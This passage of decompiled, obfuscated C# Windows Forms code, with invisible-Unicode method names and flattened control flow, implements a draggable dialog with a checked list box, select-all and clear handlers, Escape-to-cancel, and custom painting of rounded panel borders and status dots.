		static void _200B_206E_206D_202C_202E_202A_202E_206A_206F_206F_206E_202E_206F_206F_200D_202B_202E_206B_206C_200C_202C_200E_202A_200D_202B_200B_200E_200D_200D_206F_200F_206D_200B_202B_206F_202E_206F_206D_200B_202B_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static IAsyncResult _206B_200F_206E_202C_206E_200B_206D_200B_206B_200C_206E_200D_200E_200C_202B_200B_200C_202B_202E_206A_202D_206F_202B_206C_206C_200C_202C_206C_202A_202A_206A_200B_206A_202E_206C_202C_206D_202B_200D_200C_202E(Control P_0, Delegate P_1)
		{
			return P_0.BeginInvoke(P_1);
		}

		static void _206B_206C_202A_202A_200F_202B_202E_202E_200F_202C_206D_202B_206B_202C_206F_202E_200C_202A_202E_206F_202D_200D_206C_202C_200D_202C_200B_202B_206A_202B_206A_206B_200D_200D_202D_206B_200B_200B_202B_202B_202E(Control P_0, string P_1)
		{
			P_0.Text = P_1;
		}

		static void _206B_206A_202B_206D_206E_206B_206F_202B_200E_206D_206B_206D_202D_200F_202D_200B_200D_202E_200D_202A_206C_206E_206F_206B_202E_206F_200F_206A_200E_206E_206C_200C_206C_202E_206F_206D_202C_202C_206E_206B_202E(Control P_0, Color P_1)
		{
			P_0.ForeColor = P_1;
		}

		static void _200C_202B_206A_206C_200D_200B_202D_202A_206B_206A_206C_202A_206A_200F_202C_206D_202B_206A_206C_200D_206C_206F_200B_200E_200C_202B_202E_206A_206C_206B_206E_206F_200F_202C_206D_200B_202E_206E_200D_200E_202E(Form P_0)
		{
			P_0.Close();
		}

		static Keys _206A_206D_202D_200F_200C_200B_202A_202A_206F_206F_202C_206C_206F_202A_202C_206B_202B_206F_206D_200D_202B_200B_206A_202B_206C_206C_202E_206E_206B_200C_206A_206D_200F_206F_202C_200C_200B_200F_200C_202B_202E(KeyEventArgs P_0)
		{
			return P_0.KeyCode;
		}

		static int _206F_206D_206C_206E_202C_202C_206D_200B_200D_200D_202A_200C_206D_206B_206F_200E_200E_202E_200C_206B_202B_206F_200F_206E_206F_200E_206A_200B_200B_206E_200C_202D_200E_200E_202C_202A_202C_206F_206F_206C_202E(MouseEventArgs P_0)
		{
			return P_0.X;
		}

		static int _200D_206F_200D_202A_202B_200B_206B_200D_200E_202D_202E_206C_206E_202C_200C_202B_202A_200F_202A_202A_206F_202E_202B_200B_206C_200C_206A_200B_200B_202E_200F_202A_202D_206C_206A_206F_202A_202E_206D_206F_202E(MouseEventArgs P_0)
		{
			return P_0.Y;
		}

		static int _200F_206B_206F_206D_200B_202D_206F_206F_206E_200F_206A_202A_202D_206E_206B_206C_200D_200C_200C_202B_206C_202D_206B_202A_202D_202C_206F_206F_200E_202C_202D_206B_206E_206E_200F_206C_206F_202B_206D_200D_202E(Control P_0)
		{
			return P_0.Left;
		}

		static void _200D_206D_200F_200F_202C_200D_206E_202C_206B_200F_200E_202A_202B_200C_206E_206A_206F_202E_206E_206F_202D_206E_202D_202B_206B_206E_206C_206A_202C_202D_206A_200C_206E_200C_202B_202B_202D_206F_202C_206F_202E(Control P_0, int P_1)
		{
			P_0.Left = P_1;
		}

		static int _206D_200C_206E_202E_202E_200E_206B_206F_202B_202D_206E_200B_206F_202C_200F_206D_206D_202A_200D_200F_200C_202D_206D_202C_206D_202D_200F_206F_206D_202B_206E_200B_202C_200C_206D_206B_200F_202D_206D_202C_202E(Control P_0)
		{
			return P_0.Top;
		}

		static void _200F_206B_206C_202A_200D_200B_202A_206A_202D_206C_206A_206F_206C_202B_202C_200C_206F_200F_200F_200B_200F_206A_202E_202C_206B_200D_200D_200F_200E_202B_206D_200E_200E_200B_202E_202B_200F_206B_200E_200E_202E(Control P_0, int P_1)
		{
			P_0.Top = P_1;
		}
	}

	[CompilerGenerated]
	private sealed class _Ad
	{
		public Form _ni;

		public CheckedListBox _1G;

		public Action<int, CheckState> _sm;

		public List<int> _dC;

		public bool _ph;

		public Point _Ok;

		public bool[] _Xh;

		public long[] _HE;

		public void _fe(int P_0, CheckState P_1)
		{
			int num = 0;
			long num2 = 0L;
			int num5 = default;
			bool flag = default;
			while (true)
			{
				int num3 = 1192845600;
				while (true)
				{
					uint num4;
					bool flag2;
					switch ((num4 = (uint)(num3 ^ 0x5EA7374)) % 13)
					{
					case 11u:
						break;
					default:
						return;
					case 12u:
					{
						int num11;
						int num12;
						if (num5 < _HE.Length)
						{
							num11 = -69786855;
							num12 = num11;
						}
						else
						{
							num11 = -1286705387;
							num12 = num11;
						}
						num3 = num11 ^ (int)(num4 * 1183468634);
						continue;
					}
					case 6u:
						num3 = (int)(num4 * 182784149) ^ -1159368051;
						continue;
					case 1u:
						num5 = 0;
						num3 = (int)((num4 * 1040490063) ^ 0x7227FC0C);
						continue;
					case 5u:
						if (num5 != P_0)
						{
							num3 = 1934273127;
							continue;
						}
						flag2 = P_1 == CheckState.Checked;
						goto IL_00fc;
					case 2u:
					{
						int num8;
						if (num5 >= _1G.Items.Count)
						{
							num3 = 1582784690;
							num8 = num3;
						}
						else
						{
							num3 = 1316265802;
							num8 = num3;
						}
						continue;
					}
					case 10u:
						num++;
						num3 = ((int)num4 * -2078189939) ^ 0x2D4986D0;
						continue;
					case 9u:
						flag2 = _1G.GetItemChecked(num5);
						goto IL_00fc;
					case 8u:
						num2 += _HE[num5];
						num3 = ((int)num4 * -932209036) ^ 0x73C6A541;
						continue;
					case 3u:
					{
						int num9;
						int num10;
						if (flag)
						{
							num9 = 1486305155;
							num10 = num9;
						}
						else
						{
							num9 = 1474176791;
							num10 = num9;
						}
						num3 = num9 ^ ((int)num4 * -1113165561);
						continue;
					}
					case 4u:
					{
						int num6;
						int num7;
						if (_HE != null)
						{
							num6 = 1135834361;
							num7 = num6;
						}
						else
						{
							num6 = 330793328;
							num7 = num6;
						}
						num3 = num6 ^ (int)(num4 * 693746033);
						continue;
					}
					case 7u:
						num5++;
						num3 = 1852912809;
						continue;
					case 0u:
						return;
						IL_00fc:
						flag = flag2;
						num3 = 309714698;
						continue;
					}
					break;
				}
			}
		}

		public void _XI(object P_0, ItemCheckEventArgs P_1)
		{
			if (_Xh != null)
			{
				goto IL_0008;
			}
			goto IL_006a;
			IL_0008:
			int num = 490593758;
			goto IL_000d;
			IL_000d:
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x7CF99FC7)) % 8)
				{
				case 0u:
					break;
				default:
					return;
				case 1u:
				{
					int num5;
					int num6;
					if (P_1.Index < _Xh.Length)
					{
						num5 = -86210198;
						num6 = num5;
					}
					else
					{
						num5 = -691171311;
						num6 = num5;
					}
					num = num5 ^ ((int)num2 * -329970021);
					continue;
				}
				case 5u:
					goto IL_006a;
				case 7u:
					P_1.NewValue = CheckState.Unchecked;
					num = ((int)num2 * -1089323610) ^ 0x283D25F6;
					continue;
				case 6u:
				{
					int num7;
					int num8;
					if (!_Xh[P_1.Index])
					{
						num7 = 1505658912;
						num8 = num7;
					}
					else
					{
						num7 = 72075585;
						num8 = num7;
					}
					num = num7 ^ (int)(num2 * 1360524591);
					continue;
				}
				case 3u:
					return;
				case 4u:
				{
					int num3;
					int num4;
					if (P_1.NewValue != CheckState.Checked)
					{
						num3 = 1385133514;
						num4 = num3;
					}
					else
					{
						num3 = 1511351496;
						num4 = num3;
					}
					num = num3 ^ (int)(num2 * 1080492518);
					continue;
				}
				case 2u:
					return;
				}
				break;
			}
			goto IL_0008;
			IL_006a:
			_sm(P_1.Index, P_1.NewValue);
			num = 1148280445;
			goto IL_000d;
		}

		public void _bI(object P_0, EventArgs P_1)
		{
			int num = 0;
			while (true)
			{
				int num2 = 1378578319;
				while (true)
				{
					uint num3;
					switch ((num3 = (uint)(num2 ^ 0x23D77C5C)) % 10)
					{
					case 3u:
						break;
					default:
						return;
					case 5u:
						num2 = (int)(num3 * 1517814601) ^ -209873754;
						continue;
					case 8u:
					{
						int num7;
						int num8;
						if (!_Xh[num])
						{
							num7 = -1055179851;
							num8 = num7;
						}
						else
						{
							num7 = -463367788;
							num8 = num7;
						}
						num2 = num7 ^ ((int)num3 * -2091307176);
						continue;
					}
					case 1u:
					{
						int num6;
						if (num < _1G.Items.Count)
						{
							num2 = 1230102612;
							num6 = num2;
						}
						else
						{
							num2 = 1374334442;
							num6 = num2;
						}
						continue;
					}
					case 4u:
					{
						int num9;
						if (_Xh != null)
						{
							num2 = 1055634732;
							num9 = num2;
						}
						else
						{
							num2 = 1605248165;
							num9 = num2;
						}
						continue;
					}
					case 2u:
					{
						int num4;
						int num5;
						if (num >= _Xh.Length)
						{
							num4 = -2090123819;
							num5 = num4;
						}
						else
						{
							num4 = -1601229814;
							num5 = num4;
						}
						num2 = num4 ^ (int)(num3 * 1654342401);
						continue;
					}
					case 7u:
						_1G.SetItemChecked(num, value: true);
						num2 = 2060750468;
						continue;
					case 0u:
						num++;
						num2 = 494449805;
						continue;
					case 6u:
						_sm(-1, CheckState.Unchecked);
						num2 = (int)((num3 * 1066884216) ^ 0x249E093);
						continue;
					case 9u:
						return;
					}
					break;
				}
			}
		}

		public void _UH(object P_0, EventArgs P_1)
		{
			int num = 0;
			while (true)
			{
				int num2 = 1184840977;
				while (true)
				{
					uint num3;
					switch ((num3 = (uint)(num2 ^ 0x7F1F39BE)) % 5)
					{
					case 3u:
						break;
					case 2u:
					{
						int num4;
						if (num < _1G.Items.Count)
						{
							num2 = 1978444503;
							num4 = num2;
						}
						else
						{
							num2 = 2033444185;
							num4 = num2;
						}
						continue;
					}
					case 0u:
						_1G.SetItemChecked(num, value: false);
						num++;
						num2 = 594904432;
						continue;
					case 4u:
						num2 = ((int)num3 * -1715813570) ^ 0x4DCDEA12;
						continue;
					default:
						_sm(-1, CheckState.Unchecked);
						return;
					}
					break;
				}
			}
		}

		public void _NK(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			while (true)
			{
				int num = -1432730875;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -597934357)) % 3)
					{
					case 2u:
						break;
					case 1u:
						goto IL_002e;
					default:
					{
						Pen pen = new Pen(_Kj, 1f);
						try
						{
							P_1.Graphics.DrawPath(pen, graphicsPath);
						}
						finally
						{
							if (pen != null)
							{
								while (true)
								{
									IL_0088:
									int num3 = -1909398357;
									while (true)
									{
										switch ((num2 = (uint)(num3 ^ -597934357)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_008d;
										case 1u:
											goto IL_00aa;
										case 2u:
											goto end_IL_008d;
										}
										goto IL_0088;
										IL_00aa:
										((IDisposable)pen).Dispose();
										num3 = (int)(num2 * 1897907899) ^ -1811657223;
										continue;
										end_IL_008d:
										break;
									}
									break;
								}
							}
						}
						graphicsPath.Dispose();
						return;
					}
					}
					break;
					IL_002e:
					graphicsPath = _Nd(new Rectangle(0, 0, _ni.Width - 1, _ni.Height - 1), 12);
					num = ((int)num2 * -345273218) ^ -917561175;
				}
			}
		}

		public void _yk(object P_0, KeyEventArgs P_1)
		{
			if (P_1.KeyCode != Keys.Escape)
			{
				return;
			}
			while (true)
			{
				int num = 1957866887;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x3CBDEDD)) % 3)
					{
					case 2u:
						break;
					default:
						return;
					case 1u:
						goto IL_002c;
					case 0u:
						return;
					}
					break;
					IL_002c:
					_ni.DialogResult = DialogResult.Cancel;
					_ni.Close();
					num = ((int)num2 * -2126691567) ^ -1152187581;
				}
			}
		}

		public void _md(object P_0, FormClosingEventArgs P_1)
		{
			if (_ni.DialogResult != DialogResult.OK)
			{
				goto IL_0011;
			}
			goto IL_00e3;
			IL_0011:
			int num = 1686980774;
			goto IL_0016;
			IL_0016:
			int num3 = default;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x4C6F3E02)) % 9)
				{
				case 7u:
					break;
				default:
					return;
				case 0u:
					_dC.Add(num3);
					num = ((int)num2 * -123855182) ^ 0x78C136BF;
					continue;
				case 2u:
					goto IL_006a;
				case 5u:
					goto IL_008e;
				case 3u:
					num = ((int)num2 * -1991567516) ^ -713942972;
					continue;
				case 6u:
					num3++;
					num = 1846762516;
					continue;
				case 8u:
					return;
				case 4u:
					goto IL_00e3;
				case 1u:
					return;
				}
				break;
				IL_008e:
				int num4;
				if (_1G.GetItemChecked(num3))
				{
					num = 2084554334;
					num4 = num;
				}
				else
				{
					num = 116277575;
					num4 = num;
				}
				continue;
				IL_006a:
				int num5;
				if (num3 < _1G.Items.Count)
				{
					num = 1866709191;
					num5 = num;
				}
				else
				{
					num = 926092060;
					num5 = num;
				}
			}
			goto IL_0011;
			IL_00e3:
			_dC = new List<int>();
			num3 = 0;
			num = 596686646;
			goto IL_0016;
		}

		public void _uL(object P_0, MouseEventArgs P_1)
		{
			if (P_1.Button != MouseButtons.Left)
			{
				return;
			}
			while (true)
			{
				int num = -530349685;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1163588046)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 1u:
						goto IL_002f;
					case 2u:
						return;
					}
					break;
					IL_002f:
					_ph = true;
					_Ok = Control.MousePosition;
					num = (int)((num2 * 803211032) ^ 0x5EF530E6);
				}
			}
		}

		public void _aE(object P_0, MouseEventArgs P_1)
		{
			if (!_ph)
			{
				return;
			}
			while (true)
			{
				int num = 981043399;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x4F77E9F6)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 1u:
						goto IL_002d;
					case 2u:
						return;
					}
					break;
					IL_002d:
					Point mousePosition = Control.MousePosition;
					_ni.Left += mousePosition.X - _Ok.X;
					_ni.Top += mousePosition.Y - _Ok.Y;
					_Ok = mousePosition;
					num = (int)((num2 * 603103627) ^ 0x3C3F143A);
				}
			}
		}

		public void _WE(object P_0, MouseEventArgs P_1)
		{
			_ph = false;
		}

		static bool _202A_202C_202C_206D_202C_202D_206E_206C_200C_202E_200D_206A_202A_202E_202A_200E_206A_200E_200C_202E_202D_200E_202E_206C_200E_200F_206F_202A_200D_200D_206F_202D_200C_206C_202A_202C_206E_200F_200C_206F_202E(CheckedListBox P_0, int P_1)
		{
			return P_0.GetItemChecked(P_1);
		}

		static CheckedListBox.ObjectCollection _200F_206A_200C_206E_200C_206E_202E_200C_202C_206D_206D_200E_206A_200B_202B_202B_200C_200B_202D_202E_206F_200D_202A_206C_202A_206A_206A_202A_200F_200E_202B_200D_206F_200D_200C_200E_206D_200C_200D_202C_202E(CheckedListBox P_0)
		{
			return P_0.Items;
		}

		static int _202E_202B_202D_206D_206C_206E_206A_206B_202D_202C_206A_206E_200C_206C_206B_206D_206D_202A_202B_206A_202B_206F_200B_202A_206D_202B_202B_202B_202C_200C_206A_206D_202A_200B_206D_202B_202C_202E_206D_202D_202E(ListBox.ObjectCollection P_0)
		{
			return P_0.Count;
		}

		static int _200B_206D_202B_206B_206A_200B_206B_206F_202B_202C_200E_206A_206C_200D_206A_206E_202A_202C_206F_202E_206B_206D_202E_200B_200F_200F_202D_206B_206F_206F_206C_206B_200C_200F_206C_202E_206C_202A_206F_206F_202E(ItemCheckEventArgs P_0)
		{
			return P_0.Index;
		}

		static CheckState _202E_206E_206B_200D_206C_200C_200D_202B_202E_206D_202D_202D_202C_200E_200E_206C_206C_200B_206B_206E_206C_206C_200B_202E_202C_206D_206C_200F_200B_206A_206A_200F_200F_206D_200F_206F_202A_202D_202D_202D_202E(ItemCheckEventArgs P_0)
		{
			return P_0.NewValue;
		}

		static void _200F_206B_206B_202B_202E_200C_202E_202E_202C_200D_202B_202B_200D_202A_200D_200E_206D_206A_200E_202B_202B_202D_202C_202C_206C_202A_206B_202B_206B_206E_200E_200C_206B_202D_206D_202B_200F_202E_202D_206C_202E(ItemCheckEventArgs P_0, CheckState P_1)
		{
			P_0.NewValue = P_1;
		}

		static void _200D_202C_206C_200F_200B_200F_206D_206A_200E_200B_202B_202E_206F_206A_206D_202E_200D_206B_200E_202B_206A_206B_200E_206E_202A_202D_202E_202E_206E_202B_206A_202B_200E_206B_206F_206B_200C_206C_206C_206B_202E(CheckedListBox P_0, int P_1, bool P_2)
		{
			P_0.SetItemChecked(P_1, P_2);
		}

		static Graphics _206B_206C_202C_206C_202A_200D_202A_200E_206C_202C_200E_202B_202A_206B_200D_206E_206F_202A_200C_202A_200B_200C_206E_202E_206B_206A_200F_206D_200B_206D_202E_206D_202B_200F_200D_202D_200B_206B_206A_206B_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _202D_200C_200E_202E_206D_200B_206E_206A_206F_206F_202B_202B_206E_202C_202E_206F_202D_202A_206A_206C_202D_206B_206D_206D_200C_202E_200D_202D_202C_206E_206C_206D_206F_206F_200F_200D_200E_206F_200B_202C_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _206D_200C_206D_200E_200D_202E_206D_206C_206B_202E_200C_200D_206A_202C_202B_206A_200B_202D_200D_202A_202C_200F_206B_200B_206F_200F_206D_200B_206F_202E_206A_200F_206D_206B_206A_200D_200D_206D_200F_206F_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _202B_200F_200B_200B_200F_202B_206E_200E_206C_202D_200D_206E_200B_206D_206D_206C_206E_206A_206E_200F_202D_202B_200B_202D_200B_202E_206E_206B_200F_202C_202B_200D_200B_200D_202C_206F_206C_202C_200B_206B_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Pen _202B_200C_202B_200E_200B_202E_200F_202D_200D_202C_206F_202A_202E_202C_200D_202D_206E_200D_202D_200D_202D_206D_202C_202D_200D_200E_200D_202E_202B_206D_200D_206E_206D_206D_200B_200B_202A_206A_206B_200E_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _200C_202E_202C_206A_200F_206F_200F_202A_200C_202E_202E_202D_206E_202A_206B_202D_206D_202C_202E_200B_202A_202D_206B_202B_202D_206F_200F_202B_206E_206E_202B_206E_206B_202D_206D_202E_200E_200F_202A_200D_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _200B_202B_202E_206C_206F_206C_206D_200E_200E_206D_200E_206E_202D_206D_206A_206C_202C_200C_206A_200B_200E_202B_202B_206F_200C_202D_206D_202B_206C_200B_200B_200E_200F_200D_202D_206A_206E_202A_206D_200E_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static void _200D_206A_206F_202A_200E_200C_200B_206D_206D_200D_206D_200F_206D_200C_202D_206B_200B_202E_200C_202B_206A_206A_202D_206B_202C_202D_206B_202E_202A_202B_202C_202D_202B_206E_200D_206A_202D_206F_206D_202E_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static Keys _206D_202B_206B_200B_200C_202B_202B_202A_200C_206E_200E_202E_206F_206C_206F_202C_206B_200B_200B_202D_202A_206D_202E_202B_200E_206F_206E_206E_202E_206D_202A_206B_200D_200F_200B_206F_200C_202E_206C_200D_202E(KeyEventArgs P_0)
		{
			return P_0.KeyCode;
		}

		static void _200E_206A_202D_206D_200D_202C_202C_200B_206C_206B_206A_200E_206C_200C_206D_206C_206F_202B_202A_206C_202C_200C_206A_206C_200C_200D_206B_202C_206B_202C_200C_206A_206C_202C_200C_202B_202C_200D_202D_200F_202E(Form P_0, DialogResult P_1)
		{
			P_0.DialogResult = P_1;
		}

		static void _200B_200B_202D_200D_200F_200F_206F_202C_206F_206F_206D_202A_200E_200E_200F_202E_200B_202B_200C_200C_202A_200D_206A_202A_200E_200B_200B_200E_200F_200D_206E_206F_200E_200B_206D_200D_202E_202D_202C_202E_202E(Form P_0)
		{
			P_0.Close();
		}

		static DialogResult _206B_206C_206F_202A_206C_200B_206E_200B_200B_202E_200B_202E_202B_202A_206A_202B_206E_202A_202B_202A_200C_200C_206A_206A_202A_206D_200D_200D_200C_200C_206A_200B_202A_202C_202C_200F_202B_202D_206A_202D_202E(Form P_0)
		{
			return P_0.DialogResult;
		}

		static MouseButtons _200F_200C_202B_206B_202D_202D_202A_200F_206A_206A_202A_206F_200B_206D_206C_200B_206F_200C_202B_202B_206F_200D_202B_202B_206E_202E_202C_206C_202E_206D_206D_200F_206C_202C_206B_200D_200B_200D_206C_206D_202E(MouseEventArgs P_0)
		{
			return P_0.Button;
		}

		static Point _202E_202B_202B_200E_202C_206D_202D_206A_206F_200B_206C_202A_206E_206E_202B_200B_202A_202B_202E_200C_200B_200E_202D_202A_202E_200F_206C_206D_206F_206A_202A_202D_202D_206E_200E_202A_206C_206D_206A_202E()
		{
			return Control.MousePosition;
		}

		static int _200C_206E_206E_202A_200C_200D_206F_202D_202D_200B_206E_200C_206B_206C_202C_200D_206F_206E_206E_206B_200D_206F_200C_206D_200D_206E_202A_200D_206E_206F_202E_206F_206D_200F_206B_206D_206B_200C_200E_202D_202E(Control P_0)
		{
			return P_0.Left;
		}

		static void _200D_206E_202E_206E_202D_200B_202C_202E_202E_202A_206A_206C_202B_206B_200C_206E_200B_200B_206A_202C_200E_202D_202B_200F_200C_206E_200D_206F_200B_206F_202C_200F_202B_206B_200E_200C_206A_206D_206D_200C_202E(Control P_0, int P_1)
		{
			P_0.Left = P_1;
		}

		static int _206D_202D_206B_202D_206D_200B_206F_200B_200D_206B_200F_200E_200C_202D_202A_202A_206C_202D_206E_206E_200F_200B_200E_206F_200B_206D_200D_202A_202C_206B_200F_206E_206B_206C_200D_200B_202E_206F_200E_202D_202E(Control P_0)
		{
			return P_0.Top;
		}

		static void _202B_202D_200B_206F_200D_200C_206A_206A_200B_200F_206C_202C_202C_206C_206C_202E_202E_202A_202B_206F_206C_202D_206B_200C_202C_206D_200F_200B_206C_206D_202B_202B_200D_206D_200D_200C_206C_200D_206E_202B_202E(Control P_0, int P_1)
		{
			P_0.Top = P_1;
		}
	}

	[CompilerGenerated]
	private sealed class _8d
	{
		public Panel _6g;

		public void _wl(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _6g.Width - 1, _6g.Height - 1), 13);
			Pen pen = new Pen(_Kj, 1f);
			try
			{
				P_1.Graphics.DrawPath(pen, graphicsPath);
			}
			finally
			{
				if (pen != null)
				{
					while (true)
					{
						IL_0057:
						int num = -315475918;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num ^ -824812133)) % 3)
							{
							case 0u:
								break;
							default:
								goto end_IL_005c;
							case 2u:
								goto IL_007a;
							case 1u:
								goto end_IL_005c;
							}
							goto IL_0057;
							IL_007a:
							((IDisposable)pen).Dispose();
							num = (int)((num2 * 427799797) ^ 0x26689EAE);
							continue;
							end_IL_005c:
							break;
						}
						break;
					}
				}
			}
			graphicsPath.Dispose();
			if (_6g.Tag is bool)
			{
				goto IL_00a9;
			}
			int num3 = 0;
			goto IL_00e3;
			IL_00e3:
			bool flag = (byte)num3 != 0;
			int num4 = -713915561;
			goto IL_00ae;
			IL_00d0:
			num3 = (((bool)_6g.Tag) ? 1 : 0);
			goto IL_00e3;
			IL_00a9:
			num4 = -1269423266;
			goto IL_00ae;
			IL_00ae:
			while (true)
			{
				Color color;
				SolidBrush solidBrush;
				uint num2;
				switch ((num2 = (uint)(num4 ^ -824812133)) % 4)
				{
				case 3u:
					break;
				case 1u:
					goto IL_00d0;
				case 0u:
					if (!flag)
					{
						num4 = ((int)num2 * -1340676802) ^ 0x6CAC77E5;
						continue;
					}
					color = _Di;
					goto IL_010a;
				default:
					{
						color = _4H;
						goto IL_010a;
					}
					IL_010a:
					solidBrush = new SolidBrush(color);
					try
					{
						P_1.Graphics.FillEllipse(solidBrush, 11, _6g.Height / 2 - 3, 6, 6);
						return;
					}
					finally
					{
						if (solidBrush != null)
						{
							while (true)
							{
								IL_0134:
								int num5 = -1289681537;
								while (true)
								{
									switch ((num2 = (uint)(num5 ^ -824812133)) % 3)
									{
									case 0u:
										break;
									default:
										goto end_IL_0139;
									case 1u:
										goto IL_0157;
									case 2u:
										goto end_IL_0139;
									}
									goto IL_0134;
									IL_0157:
									((IDisposable)solidBrush).Dispose();
									num5 = ((int)num2 * -1428917751) ^ 0x6BFBA0F7;
									continue;
									end_IL_0139:
									break;
								}
								break;
							}
						}
					}
				}
				break;
			}
			goto IL_00a9;
		}

		static Graphics _206E_206F_200C_202C_206A_202A_200E_200D_206C_206B_206E_200E_202D_206C_206F_202A_206C_202A_202A_200C_202B_200B_200C_206A_200D_206F_206B_206B_206B_206B_202A_200E_202E_200F_206B_202A_206F_206C_202A_202C_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _200E_202B_206B_202A_200B_206A_200B_206A_202B_200B_202C_206D_206A_202B_200F_206C_200D_206B_206D_202A_202E_202E_206A_200B_206A_200F_200B_200F_206E_202C_206A_200F_206F_200D_200E_206B_200E_200B_206E_200C_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _202B_200C_200C_206A_206F_202E_202E_206E_206E_200E_202A_200B_206D_200B_206E_206A_202E_200F_200B_200F_206F_202C_202B_202B_200E_206F_200D_202D_206F_206B_206E_200F_200E_206D_202B_202C_202A_206A_202E_206D_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _202B_202D_200C_206C_200C_200C_206A_206D_200D_200D_202E_202B_202A_202B_200B_202C_206D_200D_206F_200F_206A_200E_206A_200B_200D_206A_206F_200C_206F_200D_206F_200B_206E_200C_200C_200E_202B_200B_200D_206B_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Pen _200C_200F_206C_202A_206B_206A_206B_200D_206C_202D_206D_200F_206F_200C_200F_202E_200D_206C_200E_202D_206E_206D_200B_206F_206C_206E_202E_206E_200B_206D_206E_206B_202A_202D_206B_206C_206A_202D_202B_206E_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _206B_206C_202A_202E_200C_206A_200D_206A_206C_202E_206A_202D_200C_202E_202B_206C_206B_202E_202D_206F_206C_200E_206E_206D_206F_202C_200B_200B_200E_206C_202B_202E_200C_200F_202A_202B_206A_206B_206C_200F_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _202B_200E_206F_202C_202E_206B_202E_200C_206C_206B_206E_206B_202A_202D_200B_206E_206A_200F_200F_206B_202A_206A_202A_202E_206E_200D_202B_206C_206F_202C_202D_200B_202B_206C_206B_206D_200C_206F_206B_206A_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static void _202B_200E_202D_200D_206A_202A_202B_206B_206F_202D_200F_200E_206A_206B_202E_206A_200D_206F_206E_200B_200E_200E_206A_202B_202B_200D_202D_202D_202C_202A_202E_206B_200D_202B_200D_200D_206A_206A_206E_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static object _206D_202A_206E_200D_202E_200F_202B_202D_200B_200D_206F_202B_202C_206D_200C_202B_202C_206D_202C_206C_200E_202E_200B_202C_202E_206C_202E_200E_200B_206C_202E_202A_200C_202E_206C_200B_206D_200B_206D_206C_202E(Control P_0)
		{
			return P_0.Tag;
		}

		static SolidBrush _202B_206E_200F_206A_206D_206A_202A_206E_206A_206E_206B_202E_206D_206A_206A_206F_206B_206F_206F_202A_200F_206F_206C_206D_200C_206D_200F_206C_202D_202A_206A_202B_206C_200F_200B_200F_200C_202B_200B_200E_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _206E_206A_202B_206F_202C_202E_202B_200C_202A_206B_202E_202D_202C_206E_202E_206F_202C_206B_200E_206F_206D_206E_206C_206C_200C_200E_200E_206F_206B_206B_200D_202E_202E_206B_202A_206B_202C_206F_206A_206D_202E(Graphics P_0, Brush P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.FillEllipse(P_1, P_2, P_3, P_4, P_5);
		}
	}

	[CompilerGenerated]
	private sealed class _qG
	{
		public Panel _jc;

		public void _Wf(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _jc.Width - 1, _jc.Height - 1), 13);
			try
			{
				Pen pen = new Pen(_Ej, 1f);
				try
				{
					P_1.Graphics.DrawPath(pen, graphicsPath);
				}
				finally
				{
					if (pen != null)
					{
						while (true)
						{
							IL_0057:
							int num = 138753646;
							while (true)
							{
								uint num2;
								switch ((num2 = (uint)(num ^ 0x72DA4963)) % 3)
								{
								case 0u:
									break;
								default:
									goto end_IL_005c;
								case 1u:
									goto IL_007a;
								case 2u:
									goto end_IL_005c;
								}
								goto IL_0057;
								IL_007a:
								((IDisposable)pen).Dispose();
								num = ((int)num2 * -1507634581) ^ 0x49D38480;
								continue;
								end_IL_005c:
								break;
							}
							break;
						}
					}
				}
			}
			finally
			{
				if (graphicsPath != null)
				{
					while (true)
					{
						IL_0096:
						int num3 = 815668386;
						while (true)
						{
							uint num2;
							switch ((num2 = (uint)(num3 ^ 0x72DA4963)) % 3)
							{
							case 0u:
								break;
							default:
								goto end_IL_009b;
							case 1u:
								goto IL_00b9;
							case 2u:
								goto end_IL_009b;
							}
							goto IL_0096;
							IL_00b9:
							((IDisposable)graphicsPath).Dispose();
							num3 = ((int)num2 * -1700470945) ^ 0x104A0445;
							continue;
							end_IL_009b:
							break;
						}
						break;
					}
				}
			}
			int num4 = _jc.Height / 2;
			SolidBrush solidBrush = new SolidBrush(_tF);
			try
			{
				P_1.Graphics.FillEllipse(solidBrush, 11, num4 - 3, 6, 6);
			}
			finally
			{
				if (solidBrush != null)
				{
					while (true)
					{
						IL_0101:
						int num5 = 1754832762;
